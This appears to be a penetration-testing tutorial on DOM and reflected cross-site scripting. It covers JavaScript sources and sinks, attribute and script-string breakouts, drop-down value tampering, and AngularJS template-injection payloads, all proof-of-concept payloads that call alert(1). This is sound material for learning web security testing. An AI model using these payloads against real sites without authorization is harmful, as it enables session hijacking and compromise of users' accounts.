# DOM XSS Vulnerabilities

## Introduction to DOM XSS Vulnerabilities

DOM XSS differs from reflected and stored XSS in a fundamental way — the payload never goes to the server. Everything happens client-side in JavaScript. The server returns a normal response, but the page's own JavaScript takes attacker-controlled input and writes it into the DOM unsafely.

### Sources and sinks

**Sources** — where attacker-controlled input enters the JavaScript:
```javascript
document.URL
document.location
document.location.href
document.location.search
document.location.hash
document.referrer
window.name
```

**Sinks** — dangerous functions that execute or render content:
```javascript
document.write()
document.writeln()
innerHTML
outerHTML
eval()
setTimeout("string")
setInterval("string")
Function("string")
location.href = "javascript:..."
```

If data flows from a source to a sink without sanitization — DOM XSS.

### Finding DOM XSS

```bash
# Search JavaScript files for dangerous sinks
grep -r "document.write\|innerHTML\|eval(" /path/to/js/
grep -r "location.hash\|location.search" /path/to/js/

# In Chrome DevTools — search all JS:
Ctrl+Shift+F → search for innerHTML, eval, document.write
```

---

## Discovering a Reflected DOM XSS in a Link

Some apps use JavaScript to read URL parameters and render them in the DOM:

```javascript
// Vulnerable JS code
var search = new URLSearchParams(window.location.search);
var query = search.get('q');
document.getElementById('results').innerHTML = 'Results for: ' + query;
```

The `innerHTML` assignment is the sink. `location.search` is the source.

Payload:

```
http://targetsite.com/search?q=<img src=x onerror=alert(1)>
```

The server never sees the XSS — it's processed entirely in the browser.

### Testing approach

```
1. Find a page that renders URL parameters in the DOM (check page source vs DevTools Elements)
2. If the rendered value is different from the raw HTML source → DOM manipulation happening
3. Check the JavaScript for which sink is used
4. Craft payload accordingly
```

---

## Discovering a Reflected XSS in an Image Tag!

When user input lands inside an `<img>` tag attribute:

```html
<!-- Vulnerable output -->
<img src="/images/USER_INPUT.jpg" alt="Photo">
```

### Breaking out of the attribute

```
" onload="alert(1)
" onerror="alert(1)
"><script>alert(1)</script>
" src=x onerror="alert(1)
```

### If inside `src` specifically

```javascript
// Vulnerable JS
document.getElementById('photo').src = '/uploads/' + filename;
```

Payload via URL parameter `?file=`:

```
x" onerror="alert(1)
x/../../evil
javascript:alert(1)
```

The JavaScript protocol in an image `src` doesn't execute in modern browsers, but `onerror` does when the src fails to load.

---

## Injecting Javascript Directly in a Page Script

When user input lands inside a JavaScript string:

```html
<script>
  var username = "USER_INPUT";
  greet(username);
</script>
```

Normal: `?name=alice` → `var username = "alice";`

Attack: `?name="; alert(1);//` → `var username = ""; alert(1);//";`

The `"` closes the string, `;` ends the statement, `alert(1)` executes, `//` comments out the rest.

### Variations by quote type

```javascript
var x = "USER_INPUT"   → payload: "; alert(1);//
var x = 'USER_INPUT'   → payload: '; alert(1);//
var x = `USER_INPUT`   → payload: `; alert(1);//    (template literals)
```

### Without quotes (input inserted directly as JS value)

```javascript
var id = USER_INPUT;
```

```
Payload: alert(1)
Or: 1; alert(1)
```

---

## Discovering XSS in a Drop-down Menu

Drop-down values are submitted in GET/POST requests. Users aren't supposed to modify them, but there's nothing stopping me from changing them in Burp.

```html
<select name="country">
  <option value="US">United States</option>
  <option value="GB">United Kingdom</option>
</select>
```

The submitted `country` value gets reflected somewhere on the next page. Intercept in Burp and change the value:

```
country=<script>alert(1)</script>
country=US"><script>alert(1)</script>
country="><img src=x onerror=alert(1)>
```

Developers often forget to sanitize "controlled" values like dropdowns because they assume the browser enforces the options. It doesn't.

---

## Discovering XSS in AngularJS Application

AngularJS uses a template system with `{{ }}` for data binding. If user input reaches an AngularJS template expression, template injection can lead to XSS.

### Detecting AngularJS

```html
<!-- Look for ng-app directive or ng- attributes -->
<html ng-app>
<div ng-controller="...">
<span ng-bind="...">
```

### Basic AngularJS template injection payload

```
{{7*7}}
```

If the page shows `49` instead of `{{7*7}}` — AngularJS is processing the expression.

### XSS via template injection

```javascript
// AngularJS 1.x sandbox escape (depends on version)
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}

// Simpler on unprotected versions
{{alert(1)}}
```

### Testing in search/input fields

```
Search: {{7*7}}
→ Page shows: 49   → template injection
→ Page shows: {{7*7}} → no template injection

Search: {{constructor.constructor('alert(1)')()}}
```

---


_@kayShahbaaz (kayn0x)_
